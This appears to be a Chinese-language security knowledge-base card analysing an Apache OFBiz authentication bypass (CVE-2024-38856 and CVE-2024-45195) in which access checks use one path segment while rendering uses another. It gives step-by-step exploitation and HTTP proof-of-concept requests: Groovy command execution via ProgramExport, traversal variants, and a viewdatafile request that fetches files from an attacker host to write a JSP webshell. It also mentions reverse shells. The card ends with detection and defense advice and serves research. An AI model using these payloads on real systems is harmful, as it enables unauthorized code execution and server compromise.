---
id: web-java-component-ofbiz-requesthandler-overrideviewuri-auth-mismatch
title: Apache OFBiz RequestHandler 视图覆盖鉴权不一致：按 requestUri 鉴权、按 overrideViewUri 渲染，main/受保护视图 未授权直达（CVE-2024-38856/45195）
type: scenario
domain: web
path: web/java/component
technique: ofbiz-requesthandler-overrideviewuri-auth-mismatch
tags:
- java
- ofbiz
- auth-bypass
- unauthorized
- request-handler
- view-override
- cve-2024-38856
- cve-2024-45195
cve:
- CVE-2024-38856
- CVE-2024-45195
severity: critical
confidence: high
affected_versions: 18.12.15 及之前（原文 JIRA：Affects Version/s 18.12.15，Fix Version/s 18.12.16）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1176
  verified_at: '2026-12-13T17:22:29+08:00'
  notes: 已对照原文全文与16张截图核对：requestUri与overrideViewUri拆分、main/ProgramExport直接拼接渲染、18.12.15脚本级hasPermission与18.12.16 renderView视图鉴权、viewdatafile写入shell均与原文一致；PoC未在本机复跑
url: /docs/web/java/component/web-java-component-ofbiz-requesthandler-overrideviewuri-auth-mismatch/
draft: false
kb_aliases:
- OFBiz 视图覆盖鉴权绕过
- overrideViewUri 鉴权绕过
- requestUri 与 overrideViewUri
- OFBiz main/ProgramExport 未授权
- OFBiz 匿名 controller 附加视图名
- CVE-2024-38856 根因
- CVE-2024-45195 入口
---

## 一句话结论

Apache OFBiz 的 `RequestHandler#doRequest` 把 `/webtools/control/<A>/<B>` 拆成两个变量：`requestUri`（第一段 `A`，用于选取 request-map 做鉴权）和 `overrideViewUri`（其余段 `B`，用于最终渲染视图）；鉴权结论落在 `A` 对应的 request-map 上，渲染却使用 `B` 指向的 view，于是 `/webtools/control/main/ProgramExport` 这种语法完全合法的两段路径以无需认证的 `main` 通过鉴权、实际渲染受保护的 `ProgramExport` 视图，未授权到达 Groovy 执行 sink（CVE-2024-38856）。该渲染层鉴权缺陷在 18.12.16 前未根治，同一入口又被用于 `viewdatafile` 任意文件写入（CVE-2024-45195）。

## 原理

- **路径拆分**：`RequestHandler#doRequest` 由 `request.getPathInfo()` 得到如 `/main/ProgramExport`；`getRequestUri(path)` 返回首段 `main`，`getOverrideViewUri(path)` 返回其余部分 `ProgramExport`。原文调试截图可见 `requestUri="main"`、`overrideViewUri="ProgramExport"`、完整 `path="/main/ProgramExport"` 同时存在。
- **配置对象**：`ControllerConfig` 解析各组件 `controller.xml`。`request-map uri="ProgramExport"` 带 `<security https="true" auth="true"/>`（需要登录），`view-map name="ProgramExport" type="screen"` 指向 `component://webtools/widget/EntityScreens.xml#ProgramExport`，该 screen 执行 `ProgramExport.groovy`，读取 `groovyProgram` 参数交给 GroovyShell 求值。
- **鉴权用的是 `requestUri`**：流程先做 event 预处理，再判断路由是否需要认证——此时取的是 `requestUri="main"` 对应的 request-map（`main` 本身无需认证），检查通过。
- **渲染用的是 `overrideViewUri`**：进入 `RequestHandler#renderView` 时，视图名取 `overrideViewUri`，即 `ProgramExport`；被渲染的 screen 及其脚本从未经过 `ProgramExport` request-map 的 `auth="true"` 检查。鉴权对象与执行对象不是同一个视图，这是根因。
- **为什么历史补丁没修掉**：CVE-2024-32113 时代用 `main/../ProgramExport`、`main/;/ProgramExport`、`main/%2e/%2e/ProgramExport` 等路径表示差异绕过 `ControlFilter`；官方先后在 `ControlFilter` 加 `URI.normalize()` 规范化、加 `replaceAll(";","")` 与 `replaceAll("(?i)%2e",";")` 等字符过滤。到 CVE-2024-38856 发现根本不需要穿越或分号，直接拼接 `main/ProgramExport` 即通——问题不在 URL 过滤，而在 RequestHandler 内部的鉴权/渲染对象不一致。
- **修复不完整导致 CVE-2024-45195**：CVE-2024-38856 的修复只是在 `ProgramExport.groovy`、`EntitySQLProcessor.groovy` 等脚本开头加 `security.hasPermission('ENTITY_MAINT', userLogin)` 这类脚本级权限检查，分发逻辑没变。于是换一个尚未加检查的 view 即可复用同一入口；原文用无需登录的 `viewdatafile` screen 把远程 CSV 按远程 data-file 定义写入任意路径（`DATAFILE_SAVE`），落成 JSP webshell，即 CVE-2024-45195。
- **最终修复**：18.12.16 在 `RequestHandler#renderView` 中加入 view-map 级权限检查——`viewMap.isSecurityAuth()` 且 `userLogin` 为空时执行 `checkLogin` event，失败抛 `An active login is required for view with name [...]`；同时把 request-map 的 `auth`、`https` 默认值改为 `true`。此后无论渲染谁都会鉴权。

## 触发条件

- 目标为受影响版本（原文 JIRA：18.12.15 及之前受影响，18.12.16 修复 view-map 权限）。
- `/webtools/control/*` 可从攻击面访问，且存在无需认证的 controller 段（如 `main`）。
- 受保护 view 对应的 request-map 要求 `auth="true"`，但实际渲染路径只做 requestUri 的检查；该 view 的脚本/screen 在执行前没有自己的权限检查（38856 修复前），或存在其他未加检查的 view（45195 场景）。
- 被渲染的 screen 恰好是敏感 sink：如 `ProgramExport` 的 GroovyShell 求值、`viewdatafile` 的远程数据文件写入。

## 利用步骤

1. 确认 `/webtools/control/main/` 可匿名访问，页面正常渲染（`main` 为合法且免认证的 controller）。
2. 直接把受保护视图名拼在 `main` 之后：`POST /webtools/control/main/ProgramExport`，参数 `groovyProgram=<Groovy 表达式>`；服务端以 `main` 通过鉴权、按 `overrideViewUri=ProgramExport` 渲染，返回 200 且响应中出现 `component://webtools/widget/EntityScreens.xml#ProgramExport` 的 screen 注释即说明已渲染执行。
3. 若目标 `ControlFilter` 版本对路径有过滤，可使用历史变体：`main/../ProgramExport`、`main/;/ProgramExport`、`main/%2e/%2e/ProgramExport`。
4. 将视图名换成任一未加脚本级检查的敏感 view：如 `main/viewdatafile` 配合 `DATAFILE_LOCATION`/`DEFINITION_LOCATION`/`DATAFILE_SAVE` 等参数完成任意文件写入（详见既有 viewdatafile 卡）。
5. 后续换用回显载荷、反弹 shell 或内存马。

## PoC

视图覆盖直达受保护脚本视图（原文截图请求，`groovyProgram` 使用 Unicode 转义形式提交）：

```http
POST /webtools/control/main/ProgramExport HTTP/1.1
Host: target:8443
Content-Type: application/x-www-form-urlencoded
Content-Length: 452

groovyProgram=<Groovy 表达式，如 ""id".execute()" 的转义形式>
```

历史遍历/分号变体：

```text
/webtools/control/main/../ProgramExport
/webtools/control/main/;/ProgramExport
/webtools/control/main/%2e/%2e/ProgramExport
```

CVE-2024-45195 场景（同一入口换 sink，写入 Web 目录即 JSP webshell）：

```http
POST /webtools/control/main/viewdatafile HTTP/1.1
Host: target:8443
Content-Type: application/x-www-form-urlencoded
Content-Length: 241

DATAFILE_LOCATION=http://attacker/pwn.csv&DATAFILE_SAVE=./applications/accounting/webapp/accounting/shell.jsp&DATAFILE_IS_URL=true&DEFINITION_LOCATION=http://attacker/rce.xml&DEFINITION_IS_URL=true&DEFINITION_NAME=rce
```

data-file 定义按 fixed-length 单字段声明（字段长度与 CSV 内容对齐），写入的 JSP 内容即取自 CSV。说明：按原文与截图整理，未在本机复跑。

## 变体与关联

- **ControlFilter 路径表示层**：CVE-2024-32113 用 `getRequestURI`/`getRequestURL` 对 `;`、`..`、`%2e` 的解析差异绕过过滤器，见 [[web-java-component-ofbiz-cve-2024-32113-controlfilter-traversal-programexport-rce]]；本卡是过滤器之后的 RequestHandler 内部鉴权对象不一致，无需依赖任何路径变形。
- **登录层绕过**：CVE-2023-51467 用 `requirePasswordChange=Y` 等参数绕过登录到达 ProgramExport，见 [[web-java-component-ofbiz-cve-2023-51467-programexport-auth-bypass-groovy-rce]]。
- **同机制的其它 sink**：viewdatafile 任意文件写入见 [[web-java-component-ofbiz-cve-2024-45195-viewdatafile-unauth-arbitrary-file-write]]（本卡给出其 `main` 入口与根因）；远程 decorator screen 加载见 [[web-java-component-ofbiz-cve-2024-45507-remote-screen-decorator-location-groovy-rce]]；CacheFilter 矩阵参数绕过见 [[web-java-component-ofbiz-cachefilter-matrix-uri-xmlrpc-bypass]]。
- **审计模式**：凡是框架把"用于鉴权的 URI 解析结果"与"用于分发的 URI 解析结果"拆成两个变量（如 `requestUri` vs `overrideViewUri`、默认视图 vs 显式视图、Spring `lookupPath` 与 `servletPath`），都应验证鉴权检查与最终执行的 view/路由是否为同一对象；补丁只在具体 sink 处加权限检查时，换 sink 即可复用。

## 检测与防御

- 升级到 18.12.16 或之后（view-map 级鉴权 + request-map `auth`/`https` 默认 `true`），并关闭/隔离 webtools 组件，生产环境不要暴露 `/webtools/control/*`。
- 在反向代理/WAF 层对 `/webtools/control/<controller>/<view>` 两段式路径做显式白名单，拒绝在免认证 controller 后附加 `ProgramExport`、`viewdatafile` 等敏感视图名。
- 对 custom controller 分发逻辑做代码审计：确保 auth 判定与 render 使用同一 view 对象；敏感脚本/screen 即使被借道渲染也应有独立的权限检查（白名单而非黑名单）。
- 检测：匿名请求 `/webtools/control/main/<陌生视图名>`、URL 中含 `;`/`..`/`%2e` 的 `/webtools/control/*` 请求、`groovyProgram` 参数、`DATAFILE_LOCATION`/`DEFINITION_LOCATION`/`DATAFILE_SAVE` 等参数，以及 Web 进程向 Web 目录写入 `.jsp` 与异常外连下载行为。
